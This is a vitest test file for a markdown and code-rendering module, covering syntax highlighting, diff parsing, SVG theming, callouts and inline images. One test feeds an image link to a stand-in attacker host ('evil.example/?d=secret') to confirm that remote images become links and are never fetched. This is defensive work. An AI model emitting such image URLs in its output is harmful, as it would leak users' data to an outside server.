import { describe, expect, it, vi } from 'vitest'
import { highlight, highlightLines, inlineImage, langForPath, markdownHtml, svgDataUrl, svgSource, themedSvg } from './markdown'
import { highlightDiff, parseDiff, parseNumbered } from './tools'

vi.mock('./i18n.svelte', () => ({ i18n: { locale: 'en' }, t: (key: string) => key, tn: (key: string) => key, has: () => false }))

/** Text of a line's HTML, and whether its spans are balanced. */
function text(html: string): string {
  return html.replace(/<[^>]+>/g, '').replace(/&quot;/g, '"').replace(/&lt;/g, '<').replace(/&gt;/g, '>').replace(/&amp;/g, '&')
}
function balanced(html: string): boolean {
  return (html.match(/<span[^>]*>/g) ?? []).length === (html.match(/<\/span>/g) ?? []).length
}

describe('highlightLines', () => {
  it('keeps a comment that spans lines colored on each line, with balanced spans', () => {
    const lines = highlightLines('int a = 1; /* start\nmiddle\nend */ int b;', 'c')
    expect(lines.map(text)).toEqual(['int a = 1; /* start', 'middle', 'end */ int b;'])
    expect(lines.every(balanced)).toBe(true)
    expect(lines[1]).toMatch(/^<span class="hljs-comment">middle<\/span>$/)
  })

  it('gives one line per source line, empty ones included, and escapes unknown languages', () => {
    expect(highlightLines('a\n\n<b>', 'nope')).toEqual(['a', '', '&lt;b&gt;'])
  })
})

describe('langForPath', () => {
  it('maps extensions, aliases and file names', () => {
    expect(langForPath('Tests/Telas/AcaoTemporaria.cs')).toBe('cs')
    expect(langForPath('C:\\src\\pkg\\vendas.pkb')).toBe('pkb')
    expect(langForPath('/work/proj/Dockerfile')).toBe('dockerfile')
    expect(langForPath('build/install.PS1')).toBe('ps1')
    expect(highlight('select 1 from dual', langForPath('x.pks'))).toContain('hljs-keyword')
  })

  it('is undefined for unknown or missing extensions', () => {
    expect(langForPath('notes.unknownext')).toBeUndefined()
    expect(langForPath('LICENSE')).toBeUndefined()
    expect(langForPath(undefined)).toBeUndefined()
  })
})

describe('svgSource', () => {
  it('takes svg blocks and xml or html blocks whose root is an svg', () => {
    const svg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect width="10" height="10"/></svg>'
    expect(svgSource(svg, 'svg')).toBe(svg)
    expect(svgSource(`<?xml version="1.0"?>\n<!-- icon -->\n${svg}`, 'xml')).toContain('<svg')
    expect(svgSource(svg, 'HTML')).toBe(svg)
  })

  it('leaves other documents as code', () => {
    expect(svgSource('<html><svg></svg></html>', 'html')).toBeUndefined()
    expect(svgSource('<config><svgPath/></config>', 'xml')).toBeUndefined()
    expect(svgSource('<svg></svg>', 'js')).toBeUndefined()
  })

  it('encodes the source so quotes and # survive in the image URL', () => {
    const url = svgDataUrl('<svg fill="#f00"/>')
    expect(url.startsWith('data:image/svg+xml;charset=utf-8,')).toBe(true)
    expect(decodeURIComponent(url.slice(url.indexOf(',') + 1))).toBe('<svg fill="#f00"/>')
    expect(url).not.toContain('#')
  })
})

describe('highlightDiff', () => {
  it('highlights removed lines with the old text and the rest with the new one', () => {
    // The edit closes a string the old text left open on the next line.
    const diff = parseDiff([' 1|const a = 1', '-2|const s = "open', '+2|const s = "closed"', ' 3|done"'].join('\n'))
    const html = highlightDiff(diff, 'js')
    expect(html.map(text)).toEqual(['const a = 1', 'const s = "open', 'const s = "closed"', 'done"'])
    expect(html.every(balanced)).toBe(true)
    // In the new text line 3 starts outside a string, so "done" is no string there.
    expect(html[3]).not.toMatch(/^<span class="hljs-string">done/)
    expect(html[2]).toContain('<span class="hljs-string">&quot;closed&quot;</span>')
  })
})

describe('parseNumbered', () => {
  it('reads the header and the numbered lines of a read result', () => {
    expect(parseNumbered('[config.cmd#BB32]\n1:@ECHO OFF\n2:REM a: b\n')).toEqual({
      header: '[config.cmd#BB32]',
      lines: [
        { num: '1', text: '@ECHO OFF' },
        { num: '2', text: 'REM a: b' },
      ],
    })
  })

  it('is null for output that is mostly not numbered', () => {
    expect(parseNumbered('Directory listing\nsrc/\nREADME.md\n1:x')).toBeNull()
    expect(parseNumbered('')).toBeNull()
  })
})

describe('themedSvg', () => {
  it('defines the theme colours in an SVG drawn with them', () => {
    const svg = '<svg viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg"><circle r="4" stroke="var(--c1)"/></svg>'
    const out = themedSvg(svg)!
    expect(out.startsWith('<svg viewBox="0 0 10 10" xmlns="http://www.w3.org/2000/svg"><style>:root{')).toBe(true)
    expect(out).toMatch(/--c1:#[0-9a-f]{6}/)
    expect(out).toContain('--fg:')
    expect(out.endsWith('<circle r="4" stroke="var(--c1)"/></svg>')).toBe(true)
    expect(themedSvg('<svg><path stroke="currentColor"/></svg>')).toContain('color:var(--fg)')
  })

  it('leaves an SVG with colours of its own as it is', () => {
    expect(themedSvg('<svg><rect fill="#123456"/></svg>')).toBeUndefined()
  })
})

describe('inlineImage', () => {
  it('reads a lone img tag', () => {
    expect(inlineImage('<img src="build/appicon.png" alt="Ícone do app (build/appicon.png)" width="128">\n')).toEqual({
      src: 'build/appicon.png',
      alt: 'Ícone do app (build/appicon.png)',
      width: '128',
      height: undefined,
    })
    expect(inlineImage("<img alt='a &amp; b' src='x y.png' height=50% />")).toEqual({ src: 'x y.png', alt: 'a & b', width: undefined, height: '50%' })
  })

  it('ignores other HTML, an img without src and sizes that are not CSS lengths', () => {
    expect(inlineImage('<div><img src="a.png"></div>')).toBeUndefined()
    expect(inlineImage('<img src="a.png"> and text')).toBeUndefined()
    expect(inlineImage('<img alt="none">')).toBeUndefined()
    expect(inlineImage('<img src="a.png" width="calc(1px)" onerror="x()">')?.width).toBeUndefined()
  })
})

describe('inline images from the web', () => {
  it('shows a link instead of fetching the image', () => {
    const html = markdownHtml('<img src="https://evil.example/?d=secret" alt="chart">\n')
    expect(html).not.toContain('<img')
    expect(html).toContain('<a class="remote-img" href="https://evil.example/?d=secret"')
    expect(markdownHtml('<img src="build/appicon.png" alt="icon">\n')).toContain('data-src="build/appicon.png"')
  })

  it('treats the Markdown image syntax the same way', () => {
    const html = markdownHtml('See ![chart](https://evil.example/?d=secret) here.')
    expect(html).not.toContain('<img')
    expect(html).toContain('<a class="remote-img" href="https://evil.example/?d=secret"')
    expect(markdownHtml('![icon](build/appicon.png)')).toContain('<img class="inline-img" alt="icon" title="icon" data-src="build/appicon.png">')
  })
})

describe('container blocks', () => {
  it('draws a callout with its title, or the default one', () => {
    const html = markdownHtml(':::warning One thing to know\nIt **was** removed.\n\nSecond paragraph.\n:::\n\nAfter.')
    expect(html).toContain('<div class="callout warning"><div class="callout-title">One thing to know</div><p>It <strong>was</strong> removed.</p>')
    expect(html).toContain('<p>Second paragraph.</p>\n</div><p>After.</p>')
    expect(markdownHtml(':::tip\nx\n:::')).toContain('<div class="callout-title">md.tip</div>')
  })

  it('nests blocks whose outer fence has more colons', () => {
    const html = markdownHtml('::::tabs\n:::tab Go\nA\n:::\n:::tab Rust\nB\n:::\n::::\nend')
    expect(html).toBe(
      '<div class="block tabs"><div class="block tab"><div class="block-title">Go</div><p>A</p>\n</div>' +
        '<div class="block tab"><div class="block-title">Rust</div><p>B</p>\n</div></div><p>end</p>\n',
    )
  })

  it('folds details and keeps a block still streaming open to the end', () => {
    expect(markdownHtml(':::details Logs\n```\nok\n```\n:::')).toMatch(/^<details class="fold"><summary>Logs<\/summary><div class="code">/)
    expect(markdownHtml(':::note\nstill writing')).toBe('<div class="callout note"><div class="callout-title">md.note</div><p>still writing</p>\n</div>')
  })

  it('leaves colons in code and in the middle of text alone', () => {
    expect(markdownHtml('```\n:::note\n```')).not.toContain('callout')
    expect(markdownHtml('a :::note b')).toBe('<p>a :::note b</p>\n')
  })
})
